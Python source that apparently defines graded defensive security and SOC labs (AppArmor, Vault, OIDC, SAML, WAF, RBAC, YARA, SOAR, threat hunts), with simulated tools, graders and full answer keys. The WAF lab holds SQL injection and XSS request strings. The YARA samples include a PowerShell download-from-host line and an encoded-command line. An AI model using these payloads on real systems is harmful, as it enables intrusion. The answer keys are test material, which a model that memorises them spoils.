"""Security, SOC and packet-analysis topic labs.  Everything works on files and modelled tools of one isolated lab host."""
from __future__ import annotations

import fnmatch
import re

from .dev_common import check, code, dumps, load, runs, text, wr
from .devkit import command_fail, dlab, ok

# ------------------------------------------------------------------------------------------------ AppArmor

_AA_BAD = "#include <tunables/global>\nprofile report-api /opt/report/api flags=(complain) {\n  /opt/report/** r,\n  /** rw,\n}\n"
_AA_GOOD = "#include <tunables/global>\nprofile report-api /opt/report/api {\n  /opt/report/** r,\n  /var/lib/report/** rw,\n}\n"


def _aa_allows(state, path: str, mode: str) -> bool:
    body = code(state, "report-api.apparmor")
    if "flags=(complain)" in body:
        return True
    for pattern, perms in re.findall(r"(?m)^\s*(/\S*)\s+([rwmkl]+),", body):
        if mode in perms and fnmatch.fnmatchcase(path, pattern.replace("**", "*")):
            return True
    return False


_AA_ACCESS = [("/opt/report/templates/a.html", "r", True), ("/var/lib/report/out.pdf", "w", True), ("/etc/shadow", "r", False), ("/root/.ssh/id_rsa", "r", False), ("/opt/report/api", "w", False)]


def aa_test(state, args):
    rows = [f"{'ALLOWED' if _aa_allows(state, p, m) else 'DENIED '} {m} {p}" for p, m, _ in _AA_ACCESS]
    return ok("\n".join(rows))


def _aa(want: bool, why: str):
    return lambda s: check(all(_aa_allows(s, p, m) == want for p, m, expect in _AA_ACCESS if expect == want), why)


dlab("security", "sec-apparmor-profile-confine", "medium", "The Report API's AppArmor Profile Confines Nothing",
     ticket="A test showed the report API could read /etc/shadow although it has an AppArmor profile.",
     symptom="The profile is in complain mode and allows read and write everywhere.",
     files={"report-api.apparmor": _AA_BAD, "needs.txt": "reads /opt/report/**, writes /var/lib/report/**, nothing else\n"},
     editable=("report-api.apparmor",), tools={"aa-exec-test": aa_test},
     tasks=[("The API can still read its files and write its reports", lambda s: check("flags=(complain)" not in code(s, "report-api.apparmor") and _aa_allows(s, "/var/lib/report/out.pdf", "w") and _aa_allows(s, "/opt/report/templates/a.html", "r"), "enforce the profile and keep the two needed rules")),
            ("Everything else is denied", _aa(False, "some access outside the needed paths is still allowed"))],
     fix=[wr("report-api.apparmor", _AA_GOOD), "aa-exec-test"],
     partial=[["sed -i 's/ flags=(complain)//' /root/work/report-api.apparmor"]],
     hints=["`aa-exec-test` shows what the profile allows.", "Complain mode only logs; nothing is blocked.", "Remove /** rw and write the two paths needs.txt gives.",
            "Drop flags=(complain); keep /opt/report/** r and add /var/lib/report/** rw."],
     learn=["AppArmor modes and path rules"], change="config", limits="AppArmor is modelled: path globs with r and w, complain or enforce.")

# ------------------------------------------------------------------------------------------------ SBOM matching

_SBOM = dumps({"bomFormat": "CycloneDX", "components": [{"name": "openssl", "version": "3.0.11"}, {"name": "jlog-core", "version": "2.14.1"}, {"name": "zlib", "version": "1.3.1"}]})
_ADVS = dumps([{"id": "FXL-2026-0102", "package": "jlog-core", "fixed": "2.17.1", "severity": "critical"}, {"id": "FXL-2026-0101", "package": "openssl", "version": "3.0.11", "fixed": "3.0.13", "severity": "high"},
               {"id": "FXL-2026-0199", "package": "zlib", "fixed": "1.2.13", "severity": "low"}])


def _affected(state) -> list:
    def v(x):
        return tuple(int(p) for p in x.split("."))
    have = {c["name"]: c["version"] for c in (load(state, "sbom.cdx.json") or {}).get("components", [])}
    return sorted(a["id"] for a in load(state, "advisories.json") or [] if a["package"] in have and v(have[a["package"]]) < v(a["fixed"]))


def _report(state) -> list:
    return sorted(text(state, "affected.txt").split())


dlab("security", "sec-sbom-vulnerability-match", "easy", "Which Advisories Apply to the Billing Service?",
     ticket="Three new advisories arrived. Write the ids that affect billing into affected.txt, one per line, from its SBOM.",
     symptom="The response team does not know which of the advisories apply to the shipped versions.",
     files={"sbom.cdx.json": _SBOM, "advisories.json": _ADVS, "affected.txt": ""}, editable=("affected.txt",), tools={},
     tasks=[("Every affected advisory is listed", lambda s: check(set(_affected(s)) <= set(_report(s)), "an advisory that applies is missing")),
            ("Nothing that does not apply is listed", lambda s: check(_report(s) == _affected(s), "the list holds an advisory whose fixed version is already shipped, or is empty"))],
     fix=["cd /root/work", "jq -r '.components[] | .name' sbom.cdx.json", "echo 'FXL-2026-0102' > affected.txt", "echo 'FXL-2026-0101' >> affected.txt"],
     partial=[["echo FXL-2026-0102 > /root/work/affected.txt"]],
     hints=["`jq . sbom.cdx.json` shows the shipped versions.", "An advisory applies when the shipped version is older than its fixed version.",
            "Compare the three entries of advisories.json with the SBOM.", "jlog-core and openssl are older than their fixes; zlib is newer."],
     learn=["Matching an SBOM against advisories"], change="", limits="The advisories and versions are invented for the lab.")

# ------------------------------------------------------------------------------------------------ Vault policy

_POL_BAD = 'path "secret/*" {\n  capabilities = ["create", "read", "update", "delete", "list"]\n}\n'
_POL_GOOD = 'path "secret/data/billing/*" {\n  capabilities = ["read"]\n}\n'


def _vault(state, cap: str, path: str) -> bool:
    best, caps = -1, []
    for pattern, body in re.findall(r'path\s+"([^"]+)"\s*\{[^}]*?capabilities\s*=\s*\[([^\]]*)\]', code(state, "billing.hcl")):
        stem = pattern.removesuffix("*")
        if (path == pattern or pattern.endswith("*") and path.startswith(stem)) and len(stem) > best:
            best, caps = len(stem), re.findall(r'"(\w+)"', body)
    return cap in caps and "deny" not in caps


def vault_cli(state, args):
    if args[:2] == ["token", "capabilities"] and len(args) == 3:
        got = [c for c in ("create", "read", "update", "delete", "list") if _vault(state, c, args[2])]
        return ok(", ".join(got) or "deny")
    return command_fail("usage: vault token capabilities PATH")


dlab("security", "sec-vault-policy-least-privilege", "medium", "The Billing App's Vault Token Can Read and Delete Every Secret",
     ticket="The billing application only reads its own database credential at secret/data/billing/db.",
     symptom="Its policy grants every capability on the whole KV mount.",
     files={"billing.hcl": _POL_BAD, "paths.txt": "secret/data/billing/db (needed), secret/data/payroll/db (not), secret/metadata/payroll (not)\n"},
     editable=("billing.hcl",), tools={"vault": vault_cli},
     tasks=[("The app can read its credential", lambda s: check(_vault(s, "read", "secret/data/billing/db") and not _vault(s, "read", "secret/data/payroll/db"), "billing must be readable and payroll not")),
            ("It cannot change or delete anything", lambda s: check(not any(_vault(s, c, "secret/data/billing/db") for c in ("create", "update", "delete")), "write capabilities remain")),
            ("It cannot see other teams' paths", lambda s: check(not any(_vault(s, c, p) for c in ("read", "list") for p in ("secret/data/payroll/db", "secret/metadata/payroll")), "other paths are still visible"))],
     fix=[wr("billing.hcl", _POL_GOOD), "vault token capabilities secret/data/payroll/db"],
     partial=[["sed -i 's/\\[\"create\".*\\]/[\"read\"]/' /root/work/billing.hcl"]],
     hints=["`vault token capabilities secret/data/payroll/db` shows the reach.", "KV version 2 reads go to secret/data/<path>.",
            "Narrow the path to billing and the capabilities to read.", "path \"secret/data/billing/*\" with capabilities [\"read\"]."],
     learn=["Vault policy paths and capabilities"], change="access", limits="Only path matching and capabilities of one policy are modelled.")

# ------------------------------------------------------------------------------------------------ OIDC validation

_OIDC_BAD = "verify_signature: false\nissuer: \"\"\naudience: \"\"\ncheck_expiry: true\nalgorithms: [RS256, none]\n"
_OIDC_GOOD = "verify_signature: true\nissuer: https://login.company.internal\naudience: expenses-app\ncheck_expiry: true\nalgorithms: [RS256]\n"
_TOKENS = {"employee": {}, "unsigned": {"alg": "none", "signed": False}, "other-issuer": {"iss": "https://login.partner.test"}, "other-app": {"aud": "wiki-app"}, "expired": {"expired": True}}


def _oidc(state, name: str) -> bool:
    c = load(state, "oidc.yaml")
    t = {"alg": "RS256", "signed": True, "iss": "https://login.company.internal", "aud": "expenses-app", "expired": False, **_TOKENS[name]}
    if not isinstance(c, dict) or t["alg"] not in (c.get("algorithms") or []):
        return False
    return not ((c.get("verify_signature") is True and not t["signed"]) or (c.get("issuer") and c["issuer"] != t["iss"])
                or (c.get("audience") and c["audience"] != t["aud"]) or (c.get("check_expiry") and t["expired"]))


def oidc_test(state, args):
    return ok("\n".join(f"{'accepted' if _oidc(state, n) else 'rejected'}  {n}" for n in _TOKENS))


dlab("security", "sec-oidc-token-validation", "hard", "The Expenses App Accepts Tokens Nobody Signed",
     ticket="A tester signed in to the expenses app with a token they wrote themselves.",
     symptom="The relying party checks neither signature, issuer nor audience, and allows the none algorithm.",
     files={"provider.txt": "issuer https://login.company.internal, client id expenses-app, signs with RS256\n", "oidc.yaml": _OIDC_BAD},
     editable=("oidc.yaml",), tools={"token-test": oidc_test},
     tasks=[("A genuine employee token is accepted", lambda s: check(_oidc(s, "employee") and not _oidc(s, "unsigned"), "genuine tokens in, unsigned tokens out")),
            ("Tokens of another issuer or another app are refused", lambda s: check(_oidc(s, "employee") and not _oidc(s, "other-issuer") and not _oidc(s, "other-app"), "check issuer and audience")),
            ("Unsigned and expired tokens are refused", lambda s: check(_oidc(s, "employee") and not _oidc(s, "unsigned") and not _oidc(s, "expired"), "unsigned or expired tokens still pass"))],
     fix=[wr("oidc.yaml", _OIDC_GOOD), "token-test"],
     partial=[["sed -i 's/RS256, none/RS256/' /root/work/oidc.yaml"]],
     hints=["`token-test` tries five tokens. Read which of them is accepted although it should not be.", "provider.txt names issuer, client id and algorithm.",
            "Pin the algorithm, verify the signature and compare issuer and audience.", "verify_signature true, issuer and audience from provider.txt, algorithms [RS256]."],
     learn=["What an OIDC relying party must check"], change="access", limits="Tokens are described by their claims; no cryptography is performed.")

# ------------------------------------------------------------------------------------------------ SAML

_SAML_BAD = "want_assertions_signed: false\nexpected_audience: \"\"\nmax_clock_skew_seconds: 86400\nreject_replayed_ids: false\n"
_SAML_GOOD = "want_assertions_signed: true\nexpected_audience: https://hr.company.internal/sp\nmax_clock_skew_seconds: 120\nreject_replayed_ids: true\n"
_ASSERTIONS = {"valid": {}, "unsigned": {"signed": False}, "wrong-audience": {"aud": "https://wiki.company.internal/sp"}, "hours-old": {"age": 7200}, "replayed": {"seen": True}}


def _saml(state, name: str) -> bool:
    c = load(state, "sp.yaml")
    a = {"signed": True, "aud": "https://hr.company.internal/sp", "age": 30, "seen": False, **_ASSERTIONS[name]}
    if not isinstance(c, dict):
        return False
    return not ((c.get("want_assertions_signed") and not a["signed"]) or (c.get("expected_audience") and c["expected_audience"] != a["aud"])
                or a["age"] > c.get("max_clock_skew_seconds", 0) or (c.get("reject_replayed_ids") and a["seen"]))


def saml_test(state, args):
    return ok("\n".join(f"{'accepted' if _saml(state, n) else 'rejected'}  {n}" for n in _ASSERTIONS))


def _saml_rejects(*names):
    return lambda s: check(_saml(s, "valid") and not any(_saml(s, n) for n in names), "still accepted: " + ", ".join(n for n in names if _saml(s, n)))


dlab("security", "sec-saml-assertion-checks", "medium", "The HR Portal Accepts Replayed SAML Assertions",
     ticket="A captured sign-in response to the HR portal worked again two hours later.",
     symptom="The service provider does not require signatures, an audience, a short validity window or one-time use.",
     files={"idp.txt": "SP entity id https://hr.company.internal/sp; the IdP signs every assertion\n", "sp.yaml": _SAML_BAD},
     editable=("sp.yaml",), tools={"saml-test": saml_test},
     tasks=[("Unsigned assertions and ones for another service are refused", _saml_rejects("unsigned", "wrong-audience")),
            ("Old and replayed assertions are refused", _saml_rejects("hours-old", "replayed"))],
     fix=[wr("sp.yaml", _SAML_GOOD), "saml-test"],
     partial=[["sed -i 's/want_assertions_signed: false/want_assertions_signed: true/' /root/work/sp.yaml"]],
     hints=["`saml-test` tries five assertions. Read which of them is accepted although it should not be.", "idp.txt gives the entity id. The issuer in each assertion must equal it.", "Require signature and audience, allow little clock skew, remember used ids.",
            "want_assertions_signed true, expected_audience from idp.txt, max_clock_skew_seconds 120, reject_replayed_ids true."],
     learn=["SAML service provider checks"], change="access", limits="Assertions are described by their properties; no XML or signature is processed.")

# ------------------------------------------------------------------------------------------------ WAF

_WAF_BAD = "mode: detection_only\nrules:\n  - {id: 100, field: any, match: select}\n  - {id: 200, field: any, match: script}\n"
_WAF_GOOD = "mode: blocking\nrules:\n  - {id: 100, field: q, match: \"(union[ ]+select|or[ ]+1=1)\"}\n  - {id: 200, field: any, match: \"<script\"}\n"
_REQUESTS = [("attack", "q", "x' UNION SELECT password FROM users"), ("attack", "q", "1 or 1=1"), ("attack", "comment", "<script>alert(1)</script>"),
             ("normal", "q", "select a plan"), ("normal", "comment", "the job description has a typo")]


def _waf(state) -> list:
    c = load(state, "waf.yaml")
    out = []
    for kind, field, value in _REQUESTS:
        hit = False
        for r in c.get("rules") or [] if isinstance(c, dict) else []:
            try:
                hit = hit or (r.get("field") in ("any", field) and bool(re.search(str(r.get("match"))[:80], value, re.I)))
            except re.error:
                return []
        out.append((kind, hit and c.get("mode") == "blocking"))
    return out


def waf_replay(state, args):
    got = _waf(state)
    return ok("\n".join(f"{'403' if blocked else '200'}  {r[1]}={r[2]}" for r, (_, blocked) in zip(_REQUESTS, got, strict=False))) if got else command_fail("waf.yaml is not usable")


dlab("security", "sec-waf-rule-tuning", "hard", "The WAF Logs Attacks and Blocks Nothing",
     ticket="The shop's WAF has been in detection mode since it was installed, because its rules also match customers.",
     symptom="Blocking is off and the rules fire on ordinary words such as 'select' and 'description'.",
     files={"traffic.txt": "".join(f"{k}: {f}={v}\n" for k, f, v in _REQUESTS), "waf.yaml": _WAF_BAD}, editable=("waf.yaml",), tools={"waf-replay": waf_replay},
     tasks=[("Every attack request is blocked", lambda s: check(_waf(s) and all(b for k, b in _waf(s) if k == "attack"), "an attack still gets 200")),
            ("No normal request is blocked", lambda s: check(_waf(s) and any(b for _, b in _waf(s)) and not any(b for k, b in _waf(s) if k == "normal"), "a customer request gets 403, or nothing is blocked"))],
     fix=[wr("waf.yaml", _WAF_GOOD), "waf-replay"],
     partial=[["sed -i 's/detection_only/blocking/' /root/work/waf.yaml"]],
     hints=["`waf-replay` sends the recorded requests.", "Match the attack shape, not a single word.", "Restrict the SQL rule to the q parameter.",
            "mode blocking; (union[ ]+select|or[ ]+1=1) on q; <script on any."],
     learn=["Tuning WAF rules before blocking"], change="firewall", limits="The WAF replays five recorded requests; its rules are regular expressions on one field.")

# ------------------------------------------------------------------------------------------------ Kubernetes RBAC

_RBAC_BAD = """apiVersion: rbac.authorization.k8s.io/v1
kind: ClusterRole
metadata:
  name: ci-deployer
rules:
  - apiGroups: ["*"]
    resources: ["*"]
    verbs: ["*"]
"""
_RBAC_GOOD = """apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  name: ci-deployer
  namespace: shop
rules:
  - apiGroups: ["apps"]
    resources: ["deployments"]
    verbs: ["get", "list", "watch", "patch", "update"]
"""


def _can(state, verb: str, resource: str, ns: str) -> bool:
    d = load(state, "role.yaml")
    if not isinstance(d, dict) or (d.get("kind") == "Role" and (d.get("metadata") or {}).get("namespace") != ns):
        return False
    group = "apps" if resource == "deployments" else ""
    return any({group, "*"} & set(r.get("apiGroups") or []) and {resource, "*"} & set(r.get("resources") or []) and {verb, "*"} & set(r.get("verbs") or []) for r in d.get("rules") or [])


def kube_can(state, args):
    if args[:2] != ["auth", "can-i"] or len(args) < 4:
        return command_fail("usage: kubectl auth can-i VERB RESOURCE [-n NAMESPACE]")
    ns = args[args.index("-n") + 1] if "-n" in args[:-1] else "default"
    return ok("yes") if _can(state, args[2], args[3], ns) else command_fail("no")


dlab("security", "sec-k8s-rbac-ci-deployer", "medium", "The CI Deployer Is Cluster Administrator in All but Name",
     ticket="The pipeline only updates Deployments in namespace shop, yet its token can read every Secret in the cluster.",
     symptom="A ClusterRole with wildcards is bound to the CI service account.",
     files={"pipeline.txt": "kubectl -n shop set image deployment/web web=...; kubectl -n shop rollout status deployment/web\n", "role.yaml": _RBAC_BAD},
     editable=("role.yaml",), tools={"kubectl": kube_can},
     tasks=[("The pipeline can still update deployments in shop", lambda s: check(all(_can(s, v, "deployments", "shop") for v in ("get", "list", "watch", "patch")) and not _can(s, "get", "secrets", "shop"), "deploying must work without Secret access")),
            ("Nothing outside namespace shop", lambda s: check(not _can(s, "get", "deployments", "kube-system") and _can(s, "patch", "deployments", "shop"), "the role still reaches other namespaces")),
            ("It cannot delete deployments", lambda s: check(not _can(s, "delete", "deployments", "shop") and _can(s, "patch", "deployments", "shop"), "delete is not needed"))],
     fix=[wr("role.yaml", _RBAC_GOOD), "kubectl auth can-i patch deployments -n shop"],
     partial=[["sed -i 's/verbs: \\[\"\\*\"\\]/verbs: [\"get\", \"list\", \"watch\", \"patch\"]/' /root/work/role.yaml"]],
     hints=["`kubectl auth can-i get secrets -n shop` should say no.", "pipeline.txt shows what the job really does.", "A Role is limited to its namespace; name group, resource and verbs.",
            "kind Role in shop, apiGroups [apps], resources [deployments], verbs get, list, watch, patch, update."],
     learn=["Role versus ClusterRole", "kubectl auth can-i"], change="access", limits="RBAC is modelled for this one role document.")

# ------------------------------------------------------------------------------------------------ Secret rotation

_ROT_BAD = "database_users: [billing_a]\napp_credential: billing_a\nrevoked: []\nrotation_days: 0\n"


def _rotation(state) -> dict:
    d = load(state, "rotation.yaml")
    d = d if isinstance(d, dict) else {}
    users, app, revoked = d.get("database_users") or [], d.get("app_credential"), d.get("revoked") or []
    return {"serving": app in users and app not in revoked, "moved": app == "billing_b" and "billing_b" in users,
            "revoked": "billing_a" in revoked, "scheduled": 0 < (d.get("rotation_days") or 0) <= 90}


def rotation_check(state, args):
    got = _rotation(state)
    if not got["serving"]:
        return command_fail("billing: 500 password authentication failed (the app's credential does not work)")
    runs(state).append(["ok", load(state, "rotation.yaml").get("app_credential"), got["revoked"]])
    return ok("billing: 200")


def _overlap(state):
    seen = [r for r in runs(state) if r[0] == "ok"]
    return check(["ok", "billing_b", False] in seen and _rotation(state)["revoked"], "verify the app on the new credential before the old one is revoked")


dlab("security", "sec-secret-rotation-overlap", "medium", "Rotate a Leaked Database Password Without an Outage",
     ticket="The billing_a password appeared in a log. Rotate it: the app must keep answering the whole time.",
     symptom="There is only one database user, no rotation schedule, and changing its password in place would break the app.",
     files={"leak.txt": "billing_a password seen in application log on app-prod-01\n", "rotation.yaml": _ROT_BAD}, editable=("rotation.yaml",), tools={"healthcheck": rotation_check},
     tasks=[("The application uses the new user billing_b", lambda s: check(_rotation(s)["moved"] and _rotation(s)["serving"], "create billing_b and point the app at it")),
            ("It was verified on billing_b before billing_a was revoked", _overlap),
            ("Rotation is scheduled at most every 90 days", lambda s: check(_rotation(s)["scheduled"] and _rotation(s)["moved"], "no rotation_days"))],
     fix=["sed -i 's/database_users: \\[billing_a\\]/database_users: [billing_a, billing_b]/' /root/work/rotation.yaml",
          "sed -i 's/app_credential: billing_a/app_credential: billing_b/' /root/work/rotation.yaml", "healthcheck",
          "sed -i 's/revoked: \\[\\]/revoked: [billing_a]/' /root/work/rotation.yaml", "sed -i 's/rotation_days: 0/rotation_days: 60/' /root/work/rotation.yaml", "healthcheck"],
     partial=[["sed -i 's/revoked: \\[\\]/revoked: [billing_a]/' /root/work/rotation.yaml"]],
     hints=["`healthcheck` tells you whether the app can sign in.", "Two users let old and new credentials overlap.", "Add billing_b, move the app, check, then revoke billing_a.",
            "database_users [billing_a, billing_b]; app_credential billing_b; healthcheck; revoked [billing_a]; rotation_days 60."],
     learn=["Two-user rotation"], change="access", limits="The database and app are modelled by rotation.yaml; no password is stored.")

# ------------------------------------------------------------------------------------------------ SOC: search languages

_SIGNINS = ([{"user": f"user{i:02d}", "ip": "203.0.113.50", "result": "failure", "app": "vpn"} for i in range(1, 9)]
            + [{"user": "user03", "ip": "203.0.113.50", "result": "success", "app": "vpn"}]
            + [{"user": "kim", "ip": "10.20.9.14", "result": "failure", "app": "mail"} for _ in range(9)]
            + [{"user": "kim", "ip": "10.20.9.14", "result": "success", "app": "mail"}])


def _clauses(expr: str, row: dict) -> bool:
    """`field=value`, `field == "value"`, `field != value` joined by `and` or spaces; a clause not understood matches nothing."""
    parts = re.findall(r"(\w+)\s*(==|!=|=)\s*\"?([\w.\-*]+)\"?", expr)
    rest = re.sub(r"(\w+)\s*(==|!=|=)\s*\"?([\w.\-*]+)\"?", "", expr)
    if rest.replace("and", "").strip():
        return False
    return all((str(row.get(f)) == v) != (op == "!=") for f, op, v in parts)


def _search(state, path: str, style: str):
    """Rows of `search | aggregate by field | filter` in SPL or KQL form; None when the query cannot be run."""
    stages = [x.strip() for x in " ".join(code(state, path).split()).split("|") if x.strip()]
    rows, grouped = list(load(state, "signins.json") or []), False
    for n, stage in enumerate(stages):
        agg = (re.match(r"stats (?:dc|distinct_count)\((\w+)\) as (\w+) by (\w+)$", stage) if style == "spl"
               else re.match(r"summarize (\w+) ?= ?dcount\((\w+)\) by (\w+)$", stage))
        cmp_ = re.match(r"where (\w+) ?> ?(\d+)$", stage)
        if agg:
            name, field, by = (agg[2], agg[1], agg[3]) if style == "spl" else (agg[1], agg[2], agg[3])
            groups: dict = {}
            for r in rows:
                groups.setdefault(r.get(by), set()).add(r.get(field))
            rows, grouped = [{by: k, name: len(v)} for k, v in groups.items()], True
        elif cmp_ and grouped:
            rows = [r for r in rows if r.get(cmp_[1], 0) > int(cmp_[2])]
        elif style == "spl" and n == 0:
            rows = [r for r in rows if _clauses(stage.removeprefix("search "), {**r, "index": "auth"})]
        elif style == "kql" and n == 0:
            if stage != "SigninLogs":
                return None
        elif style == "kql" and stage.startswith("where ") and not grouped:
            rows = [r for r in rows if _clauses(stage[6:], r)]
        else:
            return None
    return rows if grouped else None


def _spray_found(state, path, style):
    got = _search(state, path, style)
    return check(got is not None and [r.get("ip") for r in got] == ["203.0.113.50"], "the query must return the spraying address and only it")


def _runner(path: str, style: str):
    def run(state, args):
        got = _search(state, path, style)
        return command_fail(f"{path}: search error: a stage is not understood") if got is None else ok("\n".join(" ".join(f"{k}={v}" for k, v in r.items()) for r in got) or "no results")
    return run


def _spray_lab(slug, title, style, tool, path, bad, good, language, extra_hint):
    dlab("soc", slug, "medium", title,
         ticket=f"VPN accounts report lock-outs. Write the {language} hunt in {path} that lists source addresses failing against more than 5 different users.",
         symptom="The saved search counts failures per user, so one address trying many accounts never stands out.",
         files={"signins.json": dumps(_SIGNINS), path: bad}, editable=(path,), tools={tool: _runner(path, style)},
         tasks=[("The search finds the password spray source, and not the user who mistyped their own password", lambda s, p=path, st=style: _spray_found(s, p, st)),
                ("It counts distinct users per source address, over failures only", lambda s, p=path, st=style: check((_search(s, p, st) or [{}])[0].get("users") == 8, "count distinct users of failed sign-ins, named users, by ip"))],
         fix=[wr(path, good), f"{tool} {path}"],
         partial=[[f"sed -i 's/by user/by ip/' /root/work/{path}"]],
         hints=[f"Run `{tool} {path}` and look at what it groups by.", "A spray is one source, many users, few tries each.", extra_hint,
                "Filter failures, count distinct users AS users by ip, keep users above 5."],
         learn=[f"Aggregating sign-ins with {language}"], change="", limits=f"A small subset of {language} is evaluated: a filter, one distinct count by a field and a threshold.")


_spray_lab("soc-splunk-spl-password-spray", "The Splunk Hunt Misses a Password Spray", "spl", "splunk", "hunt.spl",
           "index=auth result=failure\n| stats dc(ip) as users by user\n| where users > 5\n",
           "index=auth result=failure\n| stats dc(user) as users by ip\n| where users > 5", "SPL", "`stats dc(field) as name by field` counts distinct values.")
_spray_lab("soc-sentinel-kql-password-spray", "The Sentinel KQL Rule Never Raises an Incident", "kql", "sentinel", "hunt.kql",
           "SigninLogs\n| where result == \"failure\"\n| summarize users = dcount(ip) by user\n| where users > 5\n",
           "SigninLogs\n| where result == \"failure\"\n| summarize users = dcount(user) by ip\n| where users > 5", "KQL", "`summarize name = dcount(field) by field` counts distinct values.")

# ------------------------------------------------------------------------------------------------ SOC: YARA

_YARA_BAD = 'rule loader_script {\n  strings:\n    $a = "powershell"\n  condition:\n    $a\n}\n'
_YARA_GOOD = 'rule loader_script {\n  strings:\n    $a = "powershell"\n    $b = "DownloadString"\n    $c = "-EncodedCommand"\n  condition:\n    $a and ($b or $c)\n}\n'
_SAMPLES = {"samples/invoice.js": 'run("powershell -nop"); x.DownloadString("http://203.0.113.9/a")\n', "samples/update.cmd": "powershell -EncodedCommand SQBFAFgA\n",
            "samples/backup.ps1": "# nightly backup, run by powershell\nCopy-Item D:/data E:/backup\n", "samples/readme.txt": "How to open PowerShell: press Start.\n"}


def _yara(state) -> set:
    rule = code(state, "loader.yar")
    strings = dict(re.findall(r'\$(\w+)\s*=\s*"([^"]+)"', rule))
    m = re.search(r"condition:\s*(.+?)\s*\}", rule, re.S)
    if not m or not strings:
        return set()
    tokens = re.findall(r"\$\w+|and|or|not|\(|\)|any of them|all of them|\S+", m[1])
    hits = set()
    for name in _SAMPLES:
        body = text(state, name)
        found = {k: v in body for k, v in strings.items()}
        expr = []
        for t in tokens:
            if t in ("and", "or", "not", "(", ")"):
                expr.append(t)
            elif t in ("any of them", "all of them"):
                expr.append(str((any if t.startswith("any") else all)(found.values())))
            elif t.startswith("$") and t[1:] in found:
                expr.append(str(found[t[1:]]))
            else:
                return set()
        try:
            if eval(compile(" ".join(expr), "<yara>", "eval"), {"__builtins__": {}}):  # noqa: S307 - True/False/and/or/not/() only
                hits.add(name)
        except SyntaxError:
            return set()
    return hits


def yara_cli(state, args):
    return ok("\n".join(f"loader_script {n}" for n in sorted(_yara(state))) or "no matches")


_BAD_SAMPLES = {"samples/invoice.js", "samples/update.cmd"}
dlab("soc", "soc-yara-loader-rule", "medium", "The YARA Rule Flags Every Admin Script",
     ticket="The loader rule quarantined the nightly backup script. It must still catch the two collected loaders.",
     symptom="One common word is the whole rule.",
     files={**_SAMPLES, "loader.yar": _YARA_BAD}, editable=("loader.yar",), tools={"yara": yara_cli},
     tasks=[("Both loader samples match", lambda s: check(_BAD_SAMPLES <= _yara(s) and "samples/backup.ps1" not in _yara(s), "the loaders must match and the backup script must not")),
            ("No harmless file matches", lambda s: check(_yara(s) == _BAD_SAMPLES, "matches: " + ", ".join(sorted(_yara(s)))))],
     fix=[wr("loader.yar", _YARA_GOOD), "yara loader.yar samples/"],
     partial=[["sed -i 's/\\$a = \"powershell\"/$a = \"DownloadString\"/' /root/work/loader.yar"]],
     hints=["`yara loader.yar samples/` lists the matches.", "Read the two bad samples: what do they do that the backup does not?",
            "Add a download and an encoded-command string and combine them.", "$a and ($b or $c) with DownloadString and -EncodedCommand."],
     learn=["YARA strings and conditions"], change="config", limits="Only literal strings with and, or, not and any/all of them are evaluated; the samples are harmless text files.")

# ------------------------------------------------------------------------------------------------ SOC: SOAR

_PB_BAD = "name: phishing-triage\nsteps:\n  - purge_mail\n  - close_case\n  - extract_indicators\n"
_PB_GOOD = "name: phishing-triage\nsteps:\n  - extract_indicators\n  - enrich_indicators\n  - analyst_approval\n  - block_sender\n  - purge_mail\n  - notify_users\n  - close_case\n"
_NEEDS = {"enrich_indicators": ["extract_indicators"], "analyst_approval": ["enrich_indicators"], "block_sender": ["analyst_approval"], "purge_mail": ["analyst_approval"],
          "notify_users": ["purge_mail"], "close_case": ["notify_users", "block_sender", "purge_mail"]}


def _playbook(state) -> list:
    d = load(state, "playbook.yaml")
    done: list = []
    for step in (d.get("steps") or []) if isinstance(d, dict) else []:
        if any(n not in done for n in _NEEDS.get(step, [])):
            break
        done.append(step)
    return done


def soar_run(state, args):
    d = load(state, "playbook.yaml")
    done = _playbook(state)
    steps = d.get("steps") or [] if isinstance(d, dict) else []
    out = "\n".join(f"done  {s}" for s in done)
    return ok(out) if done and len(done) == len(steps) else command_fail(out + f"\nFAILED {steps[len(done)] if steps else 'no steps'}: an earlier step it needs has not run")


def _pb(*need):
    return lambda s: check(all(n in _playbook(s) for n in need), "the run does not get through: " + ", ".join(need))


dlab("soc", "soc-soar-phishing-playbook", "medium", "The Phishing Playbook Deletes Mail Before Anyone Looks",
     ticket="The SOAR playbook fails half way. Deleting mail and blocking senders need an analyst's approval after enrichment.",
     symptom="Steps run in the wrong order, and several are missing.",
     files={"requirements.txt": "".join(f"{k} needs {', '.join(v)}\n" for k, v in _NEEDS.items()), "playbook.yaml": _PB_BAD}, editable=("playbook.yaml",), tools={"soar-run": soar_run},
     tasks=[("Indicators are extracted and enriched before any decision", _pb("extract_indicators", "enrich_indicators")),
            ("Containment runs only after analyst approval", _pb("analyst_approval", "block_sender", "purge_mail")),
            ("Users are told and the case closes last", lambda s: check(_playbook(s)[-2:] == ["notify_users", "close_case"], "notify, then close"))],
     fix=[wr("playbook.yaml", _PB_GOOD), "soar-run playbook.yaml"],
     partial=[[wr("playbook.yaml", "name: phishing-triage\nsteps:\n  - extract_indicators\n  - enrich_indicators\n  - analyst_approval\n  - purge_mail")]],
     hints=["`soar-run playbook.yaml` stops at the first step that cannot run.", "requirements.txt lists what each step needs.", "Order: extract, enrich, approve, contain, notify, close.",
            "extract_indicators, enrich_indicators, analyst_approval, block_sender, purge_mail, notify_users, close_case."],
     learn=["Ordering a SOAR playbook with an approval gate"], change="config", limits="The SOAR engine is modelled: each step only checks that the steps it needs have run.")

# ------------------------------------------------------------------------------------------------ SOC: memory forensics

_PSLIST = "PID    PPID  ImageFileName\n632    4     services.exe\n880    632   svchost.exe\n2412   1180  explorer.exe\n3920   2412  WINWORD.EXE\n4188   3920  svchost.exe\n"
_NETSCAN = "Proto LocalAddr:Port ForeignAddr:Port State PID Owner\nTCPv4 10.20.7.31:49712 203.0.113.77:443 ESTABLISHED 4188 svchost.exe\nTCPv4 10.20.7.31:49688 10.20.1.5:445 ESTABLISHED 880 svchost.exe\n"
_MALFIND = "PID 4188 svchost.exe  VadS PAGE_EXECUTE_READWRITE  4d 5a 90 00 (MZ header in private memory)\n"


def _vol(state, args):
    plugin = next((a for a in args if a.startswith("windows.")), "")
    out = {"windows.pslist": "pslist.txt", "windows.netscan": "netscan.txt", "windows.malfind": "malfind.txt"}.get(plugin)
    return ok(text(state, out).rstrip()) if out else command_fail("usage: vol -f mem.raw windows.pslist|windows.netscan|windows.malfind")


def _finding(key, want, why):
    return lambda s: check(re.search(rf"(?m)^{key}\s*[:=]\s*{re.escape(want)}\s*$", text(s, "findings.txt")), why)


